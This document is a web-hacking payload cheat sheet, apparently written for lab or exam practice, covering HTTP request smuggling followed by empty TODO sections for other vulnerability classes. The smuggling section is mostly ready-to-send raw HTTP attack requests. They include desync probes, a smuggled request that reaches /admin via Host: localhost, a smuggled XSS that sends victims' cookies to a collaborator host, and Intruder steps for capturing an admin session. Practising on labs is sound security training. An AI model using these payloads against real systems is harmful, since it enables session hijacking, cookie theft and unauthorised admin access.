**Foothold — steal a user/admin session (never destructive)**

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

Send it, then a normal request on the same connection; a 404 proves the desync. Only after that swap your goal in: `Host: localhost` + `/admin` (read-only) for privilege escalation, or the comment/search capture payloads above for a victim session.

```http
POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 950
Cookie: session=<YOUR_SESSION>

csrf=<CSRF>&postId=5&name=Carlos+Montoya&email=carlos%40normal-user.net&website=&comment=test
```

**Privilege escalation — read-only admin check before anything else**

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

70
GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 13

x=1
0
```

CL.TE equivalent: the Lab 6 admin probe (`Content-Length: 116`, inner `GET /admin HTTP/1.1` + `Host: localhost`). When the front-end adds a header instead, recover it from the reflection probe first and smuggle `X-<random>-Ip: 127.0.0.1`.

**Data exfiltration — smuggled XSS with cookie exfiltration (Lab 10 variant)**

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 219
Transfer-Encoding: chunked

0

GET /post?postId=5 HTTP/1.1
User-Agent: a"/><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

- Changing the `User-Agent` value changes the outer `Content-Length` — this 219 was computed for the exfil payload above; recount after any edit.

**Data exfiltration — H2.CL exploit-server variant**

Exploit server body: `document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie;` with `Content-Type: text/javascript; charset=utf-8` and file path `/resources/js`, then use the Lab 11 attack request with `<EXPLOIT_HOST>`.

**Timed-victim automation (Intruder) — for labs where the victim/admin visits on a timer**

1. Send the attack request to Intruder, attack type **Sniper**.
2. Payload: **Null payloads** — generate 1000 or continue indefinitely.
3. Uncheck **Update Content-Length**.
4. Resource pool → new pool → **maximum concurrent requests 1** → delay **300–800 ms** (800 ms verified for response queue poisoning).
5. Start and watch for `302` + `Set-Cookie: session=...` (admin login) or the differential `404`.

**MCP solvers — protocol toggle note**

If driving Burp through MCP, check the response status line of `send_http1_request`, not the tool name: if the target answers `HTTP/2`, classic CL.TE/TE.CL can never land — set `project_options.http.http2.enable_http2 = false` first, and restore it to `true` after solving. Native HTTP/2 labs keep `enable_http2 = true`.

### Under pressure — the documented mistakes

- **Update Content-Length left ON** → every probe returns a clean 200. Untick it per tab.
- **Counting with non-printable characters hidden** → off-by-one `Content-Length`.
- **Sending attack + normal request on separate connections** → no cross-request effect ever appears; use a tab group / single connection / HTTP/1 connection reuse.
- **Concluding "no smuggling" after clean classic probes** on an HTTP/2 site → H2.CL, H2.TE, splitting and queue poisoning are invisible to them; switch to native HTTP/2.
- **Guessing the front-end's added header** → `/admin` stays 403; read the real `X-<random>-Ip` from the reflection first.
- **Manual re-sends against a timer-based victim** → use the Intruder null-payload loop.
- **Editing a smuggled request without recomputing** outer CL, inner CL, and hex chunk size.
- **Forgetting `/admin` may need `Host: localhost` or the reflected `X-<random>-Ip: 127.0.0.1`.**
- **Assuming a 400/200 proves the class** → require the cross-request differential effect (404 for your path, poisoned method, captured victim request, admin page).
- **Using the lab's `/admin/delete?username=carlos` as a confirmation step** → it is the lab objective only; in the exam confirm first with a read-only request.

## OS Command Injection {#os-command-injection}

> **TODO** - add OS Command Injection payloads.

## Path Traversal {#path-traversal}

> **TODO** - add Path Traversal payloads.

## Access Control Vulnerabilities {#access-control-vulnerabilities}

> **TODO** - add Access Control Vulnerabilities payloads.

## Authentication {#authentication}

> **TODO** - add Authentication payloads.

## WebSockets {#websockets}

> **TODO** - add WebSockets payloads.

## Web Cache Poisoning {#web-cache-poisoning}

> **TODO** - add Web Cache Poisoning payloads.

## Insecure Deserialization {#insecure-deserialization}

> **TODO** - add Insecure Deserialization payloads.

## Information Disclosure {#information-disclosure}

> **TODO** - add Information Disclosure payloads.

## Business Logic Vulnerabilities {#business-logic-vulnerabilities}

> **TODO** - add Business Logic Vulnerabilities payloads.

## HTTP Host Header {#http-host-header}

> **TODO** - add HTTP Host Header payloads.

## OAuth {#oauth}

> **TODO** - add OAuth payloads.

## File Upload Vulnerabilities {#file-upload-vulnerabilities}

> **TODO** - add File Upload Vulnerabilities payloads.

## JWT {#jwt}

> **TODO** - add JWT payloads.

## Prototype Pollution {#prototype-pollution}

> **TODO** - add Prototype Pollution payloads.

## GraphQL API Vulnerabilities {#graphql-api-vulnerabilities}

> **TODO** - add GraphQL API Vulnerabilities payloads.

## Race Conditions {#race-conditions}

> **TODO** - add Race Conditions payloads.

## NoSQL Injection {#nosql-injection}

> **TODO** - add NoSQL Injection payloads.

## API Testing {#api-testing}

> **TODO** - add API Testing payloads.

## Web Cache Deception {#web-cache-deception}

> **TODO** - add Web Cache Deception payloads.

## Essential Skills {#essential-skills}

> **TODO** - add Essential Skills payloads.